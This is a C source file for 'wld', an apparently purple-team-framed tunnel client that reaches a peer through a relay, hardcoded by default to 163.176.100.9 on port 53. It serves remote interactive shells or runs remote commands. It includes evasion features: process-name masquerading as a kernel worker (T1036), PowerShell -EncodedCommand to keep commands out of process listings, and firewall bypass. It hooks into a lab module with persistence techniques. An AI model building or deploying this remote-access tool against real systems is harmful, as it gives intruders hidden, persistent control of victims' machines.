/*
 * wld - the wetland client.
 *
 * Derives a rendezvous address + PSK from a shared secret, meets its peer at
 * the relay, runs the end-to-end handshake and then tunnels data. Modes:
 *   (default)   pipe stdin/stdout
 *   -e CMD      run CMD and wire its stdio to the tunnel
 *   -i          interactive PTY shell (listener serves a shell; client goes raw)
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include "wld_proto.h"
#include "wld_net.h"
#include "wld_crypto.h"
#include "wld_tunnel.h"
#include "wld_lab.h"
#include "wld_session.h"

/* Built-in default relay — baked so `wld -s SECRET -i` / `-l -i` just work with no
 * -H/-p. Override at build with `make RELAY=host[:port]`, or at runtime with
 * $WLD_RELAY_HOST / -H / -x. */
#ifndef WLD_DEFAULT_RELAY_HOST
#define WLD_DEFAULT_RELAY_HOST "163.176.100.9"
#endif
#ifndef WLD_DEFAULT_RELAY_PORT
#define WLD_DEFAULT_RELAY_PORT "53"
#endif

#include "wld_compat.h"

#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#ifdef _WIN32
#  include <getopt.h>
#  include <io.h>
#  include <fcntl.h>
#  include <windows.h>
#else
#  include <errno.h>
#  include <termios.h>
#  include <unistd.h>
#  include <sys/wait.h>
#  include <sys/socket.h>
#  if defined(__APPLE__) || defined(__FreeBSD__) || defined(__NetBSD__) || defined(__OpenBSD__)
#    include <util.h>   /* forkpty on BSD/macOS */
#  else
#    include <pty.h>    /* forkpty on Linux (glibc) */
#  endif
#endif

static int g_verbose;
#define VLOG(...) do { if (g_verbose) fprintf(stderr, __VA_ARGS__); } while (0)

static void
die(const char *msg)
{
	fprintf(stderr, "wld: %s\n", msg);
	exit(1);
}

/* ---- secret generation -------------------------------------------------- */
static char *
gen_secret(void)
{
	static const char alpha[] =
	    "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789"; /* no 0/O/1/I/l */
	const int n = 20;
	char *s = malloc(n + 1);
	uint8_t rnd[64];
	if (s == NULL || wld_random(rnd, sizeof rnd) != 0)
		die("rng failure");
	for (int i = 0; i < n; i++)
		s[i] = alpha[rnd[i] % (sizeof alpha - 1)];
	s[n] = '\0';
	return s;
}

static char *
read_secret_file(const char *path)
{
	FILE *f = fopen(path, "r");
	if (f == NULL)
		die("cannot open secret file");
	char buf[512];
	if (fgets(buf, sizeof buf, f) == NULL)
		die("empty secret file");
	fclose(f);
	buf[strcspn(buf, "\r\n")] = '\0';
	if (buf[0] == '\0')
		die("empty secret");
	return strdup(buf);
}

/* ---- relay rendezvous --------------------------------------------------- */

/*
 * Connect to the relay with the given address+role, send the hello and wait
 * for START. Returns the connected tunnel fd, or -1 on error, -2 on "no server"
 * (so the caller can retry a neighbouring epoch).
 */
static int
rendezvous(const char *host, const char *port, uint8_t role, int wait_flag,
           const uint8_t addr[WLD_ADDR_LEN], const uint8_t token[WLD_TOKEN_LEN])
{
	int fd = wld_tcp_connect(host, port);
	if (fd < 0) {
		fprintf(stderr, "wld: cannot reach relay %s:%s: %s\n",
		    host, port, strerror(errno));
		return -1;
	}

	struct wld_hello h;
	memset(&h, 0, sizeof h);
	h.magic[0] = WLD_MAGIC0; h.magic[1] = WLD_MAGIC1; h.magic[2] = WLD_MAGIC2;
	h.version = WLD_PROTO_VERSION;
	h.role = role;
	h.flags = wait_flag ? WLD_HF_WAIT : 0;
	memcpy(h.addr, addr, WLD_ADDR_LEN);
	memcpy(h.token, token, WLD_TOKEN_LEN);

	if (wld_write_all(fd, &h, sizeof h) != 0) {
		wld_closesocket(fd);
		return -1;
	}

	for (;;) {
		uint8_t t;
		if (wld_read_all(fd, &t, 1) != 0) {
			wld_closesocket(fd);
			return -1;
		}
		if (t == WLD_R_WAIT) {
			VLOG("wld: registered, waiting for peer...\n");
			continue;
		}
		if (t == WLD_R_START) {
			VLOG("wld: peer matched, starting handshake\n");
			return fd;
		}
		if (t == WLD_R_ERR) {
			uint8_t code = 0;
			wld_read_all(fd, &code, 1);
			wld_closesocket(fd);
			if (code == WLD_E_NOSRV)
				return -2;
			fprintf(stderr, "wld: relay error: %s\n", wld_err_str(code));
			return -1;
		}
		/* unexpected */
		wld_closesocket(fd);
		return -1;
	}
}

/* ---- modes -------------------------------------------------------------- */

static int
mode_pipe(int tun, wld_session *sess)
{
	return wld_pump(tun, STDIN_FILENO, STDOUT_FILENO, sess);
}

#ifndef _WIN32  /* exec + PTY modes rely on fork/forkpty/termios (POSIX only) */

static int
mode_exec(int tun, wld_session *sess, const char *cmd)
{
	int sp[2];
	if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) != 0)
		return -1;

	pid_t pid = fork();
	if (pid < 0)
		return -1;
	if (pid == 0) {
		/* child: wire sp[1] to stdio and exec */
		close(sp[0]);
		dup2(sp[1], STDIN_FILENO);
		dup2(sp[1], STDOUT_FILENO);
		dup2(sp[1], STDERR_FILENO);
		if (sp[1] > STDERR_FILENO)
			close(sp[1]);
		execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);
		_exit(127);
	}
	close(sp[1]);
	int rc = wld_pump(tun, sp[0], sp[0], sess);
	close(sp[0]);
	int st;
	waitpid(pid, &st, 0);
	return rc;
}

/* Listener serves an interactive login shell over a PTY. */
static int
mode_pty_server(int tun, wld_session *sess, const char *shell)
{
	int master;
	pid_t pid = forkpty(&master, NULL, NULL, NULL);
	if (pid < 0)
		return -1;
	if (pid == 0) {
		setenv("TERM", getenv("TERM") ? getenv("TERM") : "xterm-256color", 1);
		execl(shell, shell, "-i", (char *)NULL);
		execl("/bin/sh", "sh", "-i", (char *)NULL);
		_exit(127);
	}
	int rc = wld_pump(tun, master, master, sess);
	close(master);
	int st;
	waitpid(pid, &st, 0);
	return rc;
}

/* Connector drives the remote PTY: put local terminal in raw mode. */
static struct termios g_saved_tio;
static int g_tio_saved;

static void
restore_tio(void)
{
	if (g_tio_saved)
		tcsetattr(STDIN_FILENO, TCSANOW, &g_saved_tio);
}

static int
mode_pty_client(int tun, wld_session *sess)
{
	if (isatty(STDIN_FILENO)) {
		if (tcgetattr(STDIN_FILENO, &g_saved_tio) == 0) {
			g_tio_saved = 1;
			atexit(restore_tio);
			struct termios raw = g_saved_tio;
			cfmakeraw(&raw);
			tcsetattr(STDIN_FILENO, TCSANOW, &raw);
		}
	}
	int rc = wld_pump(tun, STDIN_FILENO, STDOUT_FILENO, sess);
	restore_tio();
	return rc;
}

#else  /* _WIN32: listener-side shell / command execution (pipe-based, no PTY) */

static const char wld_b64tab[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static int
b64_encode(const unsigned char *src, size_t slen, char *dst, size_t dlen)
{
	size_t i, o = 0;
	for (i = 0; i < slen; i += 3) {
		unsigned b0 = src[i];
		unsigned b1 = (i + 1 < slen) ? src[i + 1] : 0;
		unsigned b2 = (i + 2 < slen) ? src[i + 2] : 0;
		if (o + 4 >= dlen) return -1;
		dst[o++] = wld_b64tab[b0 >> 2];
		dst[o++] = wld_b64tab[((b0 & 3) << 4) | (b1 >> 4)];
		dst[o++] = (i + 1 < slen) ? wld_b64tab[((b1 & 0xf) << 2) | (b2 >> 6)] : '=';
		dst[o++] = (i + 2 < slen) ? wld_b64tab[b2 & 0x3f] : '=';
	}
	if (o < dlen) dst[o] = '\0';
	return (int)o;
}

/* Encode cmd as UTF-16LE then Base64 for PowerShell -EncodedCommand. */
static int
ps_encode(const char *cmd, char *dst, size_t dlen)
{
	size_t clen = strlen(cmd);
	unsigned char *u16 = malloc(clen * 2);
	if (!u16) return -1;
	for (size_t i = 0; i < clen; i++) {
		u16[i * 2]     = (unsigned char)cmd[i];
		u16[i * 2 + 1] = 0;
	}
	int r = b64_encode(u16, clen * 2, dst, dlen);
	free(u16);
	return r;
}

/*
 * Windows has no fork/forkpty, but CreateProcess with redirected pipes gives a
 * working shell: interactive (-i) spawns cmd.exe; -e CMD encodes the command as
 * a PowerShell -EncodedCommand (UTF-16LE Base64) so the plaintext never appears
 * in the process argument list. The child's stdio is wired to pipes whose parent
 * ends become CRT fds fed to the (thread-based) Windows pump.
 *
 * Interactive mode uses cmd.exe rather than a PowerShell iex loop: PowerShell
 * serialises error output as CLIXML even with -OutputFormat Text when stdout is
 * a pipe, which produces garbage on the remote terminal. cmd.exe emits plain
 * text unconditionally. /Q suppresses command echoing over the pipe.
 */
static int
mode_win_shell(int tun, wld_session *sess, const char *cmd)
{
	char enc[8192];
	char cmdline[8192];
	if (cmd != NULL) {
		/* -e CMD: encode as PowerShell EncodedCommand */
		if (ps_encode(cmd, enc, sizeof enc) < 0) return -1;
		snprintf(cmdline, sizeof cmdline,
		    "powershell.exe -NonInteractive -NoProfile -OutputFormat Text -EncodedCommand %s", enc);
	} else {
		/* -i interactive: cmd.exe with /Q (echo off) reads stdin line by line */
		snprintf(cmdline, sizeof cmdline, "cmd.exe /Q");
	}

	SECURITY_ATTRIBUTES sa; ZeroMemory(&sa, sizeof sa);
	sa.nLength = sizeof sa; sa.bInheritHandle = TRUE;

	HANDLE in_rd = NULL, in_wr = NULL, out_rd = NULL, out_wr = NULL;
	if (!CreatePipe(&in_rd, &in_wr, &sa, 0)) return -1;
	if (!CreatePipe(&out_rd, &out_wr, &sa, 0)) {
		CloseHandle(in_rd); CloseHandle(in_wr); return -1;
	}
	/* parent ends must not be inherited by the child */
	SetHandleInformation(in_wr, HANDLE_FLAG_INHERIT, 0);
	SetHandleInformation(out_rd, HANDLE_FLAG_INHERIT, 0);

	STARTUPINFOA si; ZeroMemory(&si, sizeof si); si.cb = sizeof si;
	si.dwFlags = STARTF_USESTDHANDLES;
	si.hStdInput = in_rd; si.hStdOutput = out_wr; si.hStdError = out_wr;
	PROCESS_INFORMATION pi; ZeroMemory(&pi, sizeof pi);

	BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
	    CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
	CloseHandle(in_rd); CloseHandle(out_wr); /* child ends */
	if (!ok) {
		fprintf(stderr, "wld: cannot start powershell.exe\n");
		CloseHandle(in_wr); CloseHandle(out_rd);
		return -1;
	}
	CloseHandle(pi.hThread);

	/* adopt the parent ends as CRT fds for the pump (_read/_write) */
	int fd_rd = _open_osfhandle((intptr_t)out_rd, _O_RDONLY); /* child stdout */
	int fd_wr = _open_osfhandle((intptr_t)in_wr, 0);          /* child stdin  */
	if (fd_rd < 0 || fd_wr < 0) {
		if (fd_rd >= 0) _close(fd_rd); else CloseHandle(out_rd);
		if (fd_wr >= 0) _close(fd_wr); else CloseHandle(in_wr);
		TerminateProcess(pi.hProcess, 0); CloseHandle(pi.hProcess);
		return -1;
	}

	int rc = wld_pump(tun, fd_rd, fd_wr, sess);

	TerminateProcess(pi.hProcess, 0);
	WaitForSingleObject(pi.hProcess, 1000);
	CloseHandle(pi.hProcess);
	_close(fd_rd); _close(fd_wr);
	return rc;
}

#endif /* !_WIN32 */

/* ---- public relay pool -------------------------------------------------- */
/*
 * There is no public wetland relay infrastructure: the relay speaks a custom
 * protocol, so a "public relay" is just someone running wetland-relay on a
 * reachable host. Populate the pool with your own (or a community's) relays
 * through the WLD_RELAY_POOL environment variable:
 *
 *     export WLD_RELAY_POOL="relay1.example.net:53,relay2.example.net,203.0.113.7:9000"
 *
 * Entries are "host" (uses the default port) or "host:port", comma-separated.
 * With -x, wld picks ONE entry for you; the index is derived from the shared
 * secret, so both peers land on the same relay with no extra coordination.
 */

/* Built-in fallback pool. Empty by default - add relays you actually run. */
static const char *const builtin_pool[] = {
	/* "relay.example.net:53", */
	NULL
};

struct relay_entry { char host[256]; char port[16]; };

/* Append "host" or "host:port" to a growing pool. Returns new count, or -1. */
static int
pool_add(struct relay_entry **pool, int n, const char *s, const char *defport)
{
	while (*s == ' ' || *s == '\t') s++;
	if (*s == '\0') return n;

	struct relay_entry *np = realloc(*pool, (size_t)(n + 1) * sizeof **pool);
	if (np == NULL) return -1;
	*pool = np;
	struct relay_entry *e = &np[n];

	/* Split host[:port]; skip a leading '[' for bracketed IPv6. */
	const char *colon = strrchr(s, ':');
	/* A ':' is a port separator only if what follows is all digits. */
	if (colon != NULL) {
		const char *d = colon + 1;
		for (; *d; d++) if (*d < '0' || *d > '9') { colon = NULL; break; }
		if (colon == colon + 1) colon = NULL; /* empty port */
	}

	size_t hlen = colon ? (size_t)(colon - s) : strlen(s);
	while (hlen > 0 && (s[hlen-1] == ' ' || s[hlen-1] == '\t')) hlen--;
	if (hlen == 0 || hlen >= sizeof e->host) return n; /* skip junk */
	memcpy(e->host, s, hlen);
	e->host[hlen] = '\0';

	const char *p = colon ? colon + 1 : defport;
	if (snprintf(e->port, sizeof e->port, "%s", p) >= (int)sizeof e->port)
		return n;
	return n + 1;
}

/* Build the relay pool from $WLD_RELAY_POOL, else the built-in list. */
static int
build_pool(struct relay_entry **pool, const char *defport)
{
	int n = 0;
	*pool = NULL;
	const char *env = getenv("WLD_RELAY_POOL");
	if (env != NULL && env[0] != '\0') {
		char *copy = strdup(env);
		if (copy == NULL) return -1;
		char *tok = copy;
		for (char *q = copy; ; q++) {
			if (*q == ',' || *q == '\0') {
				int last = (*q == '\0');
				*q = '\0';
				int r = pool_add(pool, n, tok, defport);
				if (r < 0) { free(copy); free(*pool); *pool = NULL; return -1; }
				n = r;
				tok = q + 1;
				if (last) break;
			}
		}
		free(copy);
	} else {
		for (int i = 0; builtin_pool[i] != NULL; i++) {
			int r = pool_add(pool, n, builtin_pool[i], defport);
			if (r < 0) { free(*pool); *pool = NULL; return -1; }
			n = r;
		}
	}
	return n;
}

/* ---- main --------------------------------------------------------------- */

static void
usage(const char *p)
{
	fprintf(stderr,
"wld - wetland client (connect like there is no firewall, securely)\n"
"\n"
"usage: %s [options]\n"
"  -s SECRET   shared secret (both peers must match)\n"
"  -k FILE     read the secret from FILE (first line)\n"
"  -g          generate a fresh secret, print it, and use it\n"
"  -l          listen mode (otherwise connect)\n"
"  -i          interactive PTY shell  (listener serves a shell)\n"
"  -e CMD      execute CMD, wire its stdio to the tunnel\n"
"  -w          (connect) wait for the listener to appear\n"
"  -R SECS     rotate the rendezvous address every SECS seconds\n"
"  -H HOST     relay host (default: %s, or $WLD_RELAY_HOST)\n"
"  -p PORT     relay port (default: %s, or $WLD_RELAY_PORT)\n"
"  -x          pick a public relay from the pool ($WLD_RELAY_POOL),\n"
"              chosen deterministically from the secret (both peers agree)\n"
"  -M NAME     masquerade this process's name in ps / /proc (T1036); e.g.\n"
"              -M '[kworker/0:0]'. Opt-in; authorized lab use. Still detectable\n"
"              via /proc/pid/exe (see docs/PURPLE-LAB.md).\n"
"  -v          verbose\n"
"\n"
"examples:\n"
"  wld -g -l -i                 # serve a shell, prints the secret to share\n"
"  wld -s <secret> -i           # log into that shell from anywhere\n"
"  wld -l -e 'cat > out.bin'     # receive a file\n"
"  wld -s <secret> < in.bin      # send it\n",
	    p, WLD_DEFAULT_RELAY_HOST, WLD_DEFAULT_RELAY_PORT);
	exit(1);
}

/*
 * Run one session: relay selection, rendezvous, handshake, greeting and serve.
 * Shared by main() and the lab module. Crypto/net must be
 * initialised and any -M masquerade already applied by the caller.
 */
int
wld_run_session(const struct wld_session_opts *o)
{
	const char *secret = o->secret;
	const char *host = o->host;
	const char *port = o->port;
	int listen_mode = o->listen_mode, interactive = o->interactive;
	const char *cmd = o->cmd;
	int wait_flag = o->wait_flag, use_pool = o->use_pool;
	int relay_specified = o->relay_specified;
	long epoch_secs = o->epoch_secs;
	(void)relay_specified;

	if (host == NULL) host = "163.176.100.9";
	if (port == NULL) port = WLD_RELAY_DEFAULT_PORT;

	/*
	 * Public relay pool: pick one relay deterministically from the secret so
	 * both peers meet on the same host without extra coordination.
	 */
	struct relay_entry *pool = NULL;
	if (use_pool) {
		int npool = build_pool(&pool, port);
		if (npool < 0)
			die("out of memory building relay pool");
		if (npool == 0)
			die("relay pool is empty: set WLD_RELAY_POOL=\"host:port,...\" "
			    "(or build your own relay list into the binary)");
		uint8_t sel[WLD_ADDR_LEN];
		if (wld_derive(secret, 0, sel, NULL, NULL) != 0)
			die("key derivation failed");
		uint64_t v = 0;
		for (int i = 0; i < 8; i++) v = (v << 8) | sel[i];
		int idx = (int)(v % (uint64_t)npool);
		host = pool[idx].host;
		port = pool[idx].port;
		VLOG("wld: public relay %d/%d -> %s:%s\n", idx + 1, npool, host, port);
	}

	uint64_t epoch0 = 0;
	if (epoch_secs > 0)
		epoch0 = (uint64_t)(time(NULL) / epoch_secs);

	uint8_t psk[WLD_PSK_LEN], addr[WLD_ADDR_LEN], token[WLD_TOKEN_LEN];
	if (wld_derive(secret, epoch0, addr, psk, token) != 0)
		die("key derivation failed");

	uint8_t role = listen_mode ? WLD_ROLE_LISTEN : WLD_ROLE_CONNECT;

	int tun = -1;
	if (!listen_mode && epoch_secs > 0) {
		int offs[3] = { 0, -1, +1 };
		for (int i = 0; i < 3 && tun < 0; i++) {
			uint8_t a[WLD_ADDR_LEN];
			wld_derive(secret, epoch0 + offs[i], a, NULL, NULL);
			int r = rendezvous(host, port, role, wait_flag, a, token);
			if (r >= 0) { tun = r; break; }
			if (r == -1) break;
			VLOG("wld: no listener at epoch offset %d\n", offs[i]);
		}
		if (tun < 0)
			die("no peer is listening (try -w to wait)");
	} else {
		tun = rendezvous(host, port, role, wait_flag || listen_mode, addr, token);
		if (tun == -2)
			die("no peer is listening (try -w to wait)");
		if (tun < 0)
			exit(1);
	}

	/* End-to-end handshake. Connector = initiator, listener = responder. */
	wld_session sess;
	int hs = wld_handshake(tun, !listen_mode, psk, &sess);
	if (hs == -2)
		die("handshake failed: wrong secret or active MITM (connection refused)");
	if (hs != 0)
		die("handshake failed");
	VLOG("wld: secure channel established\n");
	wld_wipe(psk, sizeof psk);

	/* One-way post-handshake greeting (listener -> connector), always exchanged
	 * to keep the record counters symmetric. Empty unless there's something to
	 * say; the connector prints it when non-empty.
	 *
	 * Windows listener signals "winshell" so the connector knows not to enter
	 * raw terminal mode: raw mode leaks terminal control bytes (ETX, ESC seqs)
	 * into the pipe that cmd.exe cannot handle. */
	int peer_winshell = 0;
	if (listen_mode) {
		char greet[256];
		greet[0] = '\0';
#ifdef _WIN32
		if (interactive)
			snprintf(greet, sizeof greet, "winshell");
#endif
		if (wld_tunnel_send_greeting(tun, &sess, greet) != 0)
			die("greeting failed");
	} else {
		char greet[512];
		if (wld_tunnel_recv_greeting(tun, &sess, greet, sizeof greet) != 0)
			die("greeting failed");
		if (strcmp(greet, "winshell") == 0)
			peer_winshell = 1;
		else if (greet[0] != '\0')
			fprintf(stderr, "%s\n", greet);
	}

	int rc;
#ifdef _WIN32
	(void)peer_winshell;
	if (listen_mode && interactive) {
		rc = mode_win_shell(tun, &sess, NULL);     /* serve cmd.exe */
	} else if (listen_mode && cmd != NULL) {
		rc = mode_win_shell(tun, &sess, cmd);      /* run `cmd /c CMD` */
	} else {
		rc = mode_pipe(tun, &sess);                /* pipe / file transfer */
	}
#else
	if (interactive) {
		if (listen_mode) {
			const char *shell = getenv("SHELL");
			rc = mode_pty_server(tun, &sess, shell ? shell : "/bin/sh");
		} else if (peer_winshell) {
			/* Windows pipe-mode shell: skip cfmakeraw to avoid sending
			 * terminal escape sequences that break cmd.exe over a pipe. */
			rc = mode_pipe(tun, &sess);
		} else {
			rc = mode_pty_client(tun, &sess);
		}
	} else if (cmd != NULL) {
		rc = mode_exec(tun, &sess, cmd);
	} else {
		rc = mode_pipe(tun, &sess);
	}
#endif

	wld_closesocket(tun);
	return rc == 0 ? 0 : 1;
}

/*
 * Full client flow (parse flags, init, resolve/generate secret, optional -M
 * masquerade, then wld_run_session). Exposed so the lab module can serve a
 * listener via `wld lab <tech> -l/-i/-e` by handing it the serve-related args.
 */
int
wld_client_run(int argc, char **argv)
{
	optind = 1;   /* reset getopt: may be called after the lab parsed args */
	const char *secret = NULL, *secret_file = NULL, *cmd = NULL;
	const char *masq_name = NULL;
	int listen_mode = 0, interactive = 0, do_gen = 0, wait_flag = 0;
	int use_pool = 0;
	long epoch_secs = 0;
	const char *host = getenv("WLD_RELAY_HOST");
	const char *port = getenv("WLD_RELAY_PORT");
	int relay_specified = (host != NULL);
#ifdef WLD_DEFAULT_RELAY_HOST
	/* Built-in default relay (top of file; override at build with
	 * make RELAY=host[:port]). Used unless overridden with $WLD_RELAY_HOST/-H/-x. */
	if (host == NULL) { host = WLD_DEFAULT_RELAY_HOST; relay_specified = 1; }
#  ifdef WLD_DEFAULT_RELAY_PORT
	if (port == NULL) port = WLD_DEFAULT_RELAY_PORT;
#  endif
#endif
	int opt;

	while ((opt = getopt(argc, argv, "s:k:gliwe:R:H:p:xM:vh")) != -1) {
		switch (opt) {
		case 's': secret = optarg; break;
		case 'k': secret_file = optarg; break;
		case 'g': do_gen = 1; break;
		case 'l': listen_mode = 1; break;
		case 'i': interactive = 1; break;
		case 'w': wait_flag = 1; break;
		case 'e': cmd = optarg; break;
		case 'R': epoch_secs = atol(optarg); break;
		case 'H': host = optarg; relay_specified = 1; break;
		case 'p': port = optarg; break;
		case 'x': use_pool = 1; relay_specified = 1; break;
		case 'M': masq_name = optarg; break;
		case 'v': g_verbose = 1; break;
		case 'h':
		default: usage(argv[0]);
		}
	}

	if (host == NULL) host = "163.176.100.9";
	if (port == NULL) port = WLD_RELAY_DEFAULT_PORT;
#ifdef _WIN32
	(void)masq_name;   /* -M process masquerade is POSIX-only (no-op on Windows) */
#endif

#ifndef _WIN32
	signal(SIGPIPE, SIG_IGN);
#endif
	if (wld_crypto_init() != 0)
		die("crypto init failed");
	if (wld_net_startup() != 0)
		die("network init failed");
#ifdef _WIN32
	_setmode(_fileno(stdin), _O_BINARY);
	_setmode(_fileno(stdout), _O_BINARY);
#endif

	char *gen = NULL;
	if (do_gen) {
		gen = gen_secret();
		secret = gen;
		fprintf(stderr, "wld: generated secret: %s\n", secret);
	} else if (secret_file != NULL) {
		secret = read_secret_file(secret_file);
	}
	if (secret == NULL || secret[0] == '\0')
		die("no secret given (use -s, -k or -g)");

#ifndef _WIN32
	/*
	 * Explicit process masquerade (-M): rename this process so `ps` shows the
	 * given name instead of `./wld ...` (T1036). Opt-in, not the default. argv
	 * is overwritten, so copy the strings we still need off it first. Still
	 * detectable via /proc/pid/exe - see docs/PURPLE-LAB.md.
	 */
	if (masq_name != NULL) {
		char *mn = strdup(masq_name);
		secret = strdup(secret);                 /* may have pointed into argv */
		if (host) host = strdup(host);
		if (port) port = strdup(port);
		if (cmd)  cmd  = strdup(cmd);
		if (mn) wld_proc_masquerade(argv, argc, mn);
	}
#endif

	struct wld_session_opts o = {
		.secret = secret, .listen_mode = listen_mode, .interactive = interactive,
		.cmd = cmd, .wait_flag = wait_flag, .epoch_secs = epoch_secs,
		.host = host, .port = port, .use_pool = use_pool,
		.relay_specified = relay_specified,
	};
	int rc = wld_run_session(&o);
	free(gen);
	return rc;
}

int
main(int argc, char **argv)
{
	/* Purple-team lab: `wld lab <technique> ...` or the `wld <technique> ...`
	 * shortcut (e.g. `wld persist`). Isolated from the tunnel path. */
	if (argc >= 2 && wld_lab_is_command(argv[1]))
		return wld_lab_main(argc, argv);
	return wld_client_run(argc, argv);
}
